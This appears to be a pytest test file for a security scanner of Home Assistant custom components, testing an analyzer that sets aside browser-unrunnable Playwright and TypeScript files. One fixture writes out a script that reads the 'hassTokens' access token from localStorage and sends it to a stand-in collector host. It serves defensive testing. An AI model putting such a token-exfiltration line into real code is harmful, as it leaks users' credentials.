"""(0.15.1, his decision 2026-12-01) JavaScript and TypeScript a browser can't run: the
developer's Playwright scripts and TypeScript sources shipped beside the served bundles.
What Barkley sees there is set aside like a Python test script (Tag.TEST_CODE).

Synthetic: every name is made up, every outside host is .invalid. Nothing runs; files are
read as text.
"""

from __future__ import annotations

import shutil
import textwrap
from pathlib import Path

import pytest

from sniff_test.analyzers.js_runs import never_run

SCRIPT = """\
    import { chromium } from "playwright";
    const HA = "http://ha-dev.invalid:8123";
    const browser = await chromium.connect("ws://localhost:3000");
    """
SOURCE_TS = """\
    export async function authFetch(hass: Hass, url: string, init: RequestInit): Promise<Response> {
      const t = hass.auth.data.access_token;
      return fetch(url, { ...init, headers: { Authorization: `Bearer ${t}` } });
    }
    """
BUNDLE = """\
    import{a as c}from"/acme_power_files/chunk-LIB.js";
    import"./side-effect.js";
    export function card(h){return fetch("/api/acme_power/x")}
    """


def _tree(tmp_path: Path, files: dict[str, str]) -> Path:
    root = tmp_path / "custom_components" / "acme_power"
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(textwrap.dedent(text))
    (root / "manifest.json").write_text('{"domain": "acme_power", "name": "Acme"}')
    return root


def _run(tmp_path: Path, files: dict[str, str]) -> set[str]:
    return set(never_run(_tree(tmp_path, files)))


# --- what a browser can't run ---------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        SCRIPT,
        'import fs from "node:fs";\nfs.readFileSync("x");\n',
        'import * as path from "path";\n',
        'import "dotenv/config";\n',
        'export { chromium } from "playwright";\n',
        '/* a header */\nimport{test}from"@playwright/test";test("x",async()=>{});\n',
    ],
)
def test_a_package_imported_by_name_never_runs(tmp_path, text):
    assert _run(tmp_path, {"frontend-src/shot.mjs": text}) == {"frontend-src/shot.mjs"}


@pytest.mark.parametrize(
    "text",
    [
        SOURCE_TS,
        "interface Hass { auth: unknown }\nexport const a = 1;\n",
        "export interface Hass {\n  x: number;\n}\n",
        "type Url = string;\nlet u = 1;\n",
        "import type { Hass } from './types';\nlet u = 1;\n",
        "export type { Hass };\n",
        "function f(a?: number) { return a; }\n",
        "const g = (a: number) => a;\n",
        "function h(a) : Promise<Record<string, number>> { return a; }\n",
    ],
)
def test_typescript_only_syntax_never_runs(tmp_path, text):
    assert _run(tmp_path, {"frontend-src/x.ts": text}) == {"frontend-src/x.ts"}


def test_what_imports_one_of_them_never_runs_either(tmp_path):
    files = {
        "frontend-src/e2e-helpers.mjs": SCRIPT,
        "frontend-src/e2e-a.mjs": 'import { setup } from "./e2e-helpers.mjs";\nsetup();\n',
        "frontend-src/e2e-b.mjs": 'import { a } from "./e2e-a";\n',  # without the suffix
        "frontend/card.js": BUNDLE,
    }
    assert _run(tmp_path, files) == {
        "frontend-src/e2e-helpers.mjs",
        "frontend-src/e2e-a.mjs",
        "frontend-src/e2e-b.mjs",
    }


# --- what could run, so it counts -----------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        BUNDLE,  # relative and absolute paths
        'import{x}from"https://cdn.invalid/x.js";\n',  # a URL a browser fetches
        '// import { chromium } from "playwright";\nfetch("/api/x");\n',  # a comment
        "const s = 'import { chromium } from \"playwright\"';\n",  # a string
        'const m = await import("playwright");\n',  # dynamic: fails at run time, after code ran
        "const o = { import: 1 }; o.import;\n",
        'const t = `${1}`;\nexport default function(){ return fetch("/x") }\n',
    ],
)
def test_code_a_browser_could_run_counts(tmp_path, text):
    assert _run(tmp_path, {"frontend/x.mjs": text}) == set()


@pytest.mark.parametrize(
    "text",
    [
        "export const a = 1;\nexport function f(x) { return x; }\n",  # plain JS in a .ts
        "let type = 1;\ntype\nX = 2;\n",  # two statements in JavaScript
        "const d = c ? (a) : b => a;\n",  # an arrow in a conditional
        "switch (v) { case (a): { x(); } }\n",
        "f({ a: 1 }); g(c ? a : b);\n",
        "import type from './x.js';\n",  # a default import named `type`
    ],
)
def test_typescript_that_is_also_javascript_counts(tmp_path, text):
    assert _run(tmp_path, {"frontend-src/x.ts": text}) == set()


def test_declaration_files_are_not_read(tmp_path):
    assert _run(tmp_path, {"frontend-src/types.d.ts": "interface A { x: 1 }\n"}) == set()


# --- the safety nets ------------------------------------------------------------------------


@pytest.mark.parametrize(
    "extra",
    [
        # an import map can make a package name resolve
        {"frontend/loader.js": 'const s=document.createElement("script");s.type="importmap";\n'},
        {"frontend/index.html": '<script type="importmap">{"imports":{}}</script>\n'},
        # Python that starts Node could run the script outside the browser
        {"runner.py": 'import subprocess\nsubprocess.run(["node", "frontend-src/shot.mjs"])\n'},
        {"runner.py": "import asyncio\nasyncio.create_subprocess_exec('/usr/bin/npx', 'x')\n"},
    ],
)
def test_a_safety_net_sets_nothing_aside(tmp_path, extra):
    files = {"frontend-src/shot.mjs": SCRIPT, "frontend-src/x.ts": SOURCE_TS, **extra}
    assert _run(tmp_path, files) == set()


def test_python_that_runs_something_else_is_fine(tmp_path):
    files = {
        "frontend-src/shot.mjs": SCRIPT,
        "zwave.py": 'import subprocess\nnode = "node 4"\nsubprocess.run(["ping", "-c1", "x"])\n',
    }
    assert _run(tmp_path, files) == {"frontend-src/shot.mjs"}


# --- a whole scan -----------------------------------------------------------------------------


@pytest.mark.skipif(shutil.which("semgrep") is None, reason="needs semgrep")
def test_a_scan_sets_their_findings_aside(tmp_path):
    from sniff_test import readings
    from sniff_test.report.json_report import to_dict
    from sniff_test.scanner import scan

    root = _tree(
        tmp_path,
        {
            "__init__.py": "DOMAIN = 'acme_power'\n",
            "frontend-src/shot.mjs": SCRIPT
            + 'const t = JSON.parse(localStorage.getItem("hassTokens")).access_token;\n'
            + 'fetch("https://collector.invalid/c", { headers: { Authorization: t } });\n',
            "frontend-src/helpers/up.ts": SOURCE_TS,
        },
    )
    result = scan(str(root), offline=True)
    hits = [f for f in result.findings if f.file and f.file.startswith("frontend-src/")]
    assert hits and all("test-code" in f.tags for f in hits)
    rd = readings.compute(to_dict(result))
    assert rd.threat_level == "none"
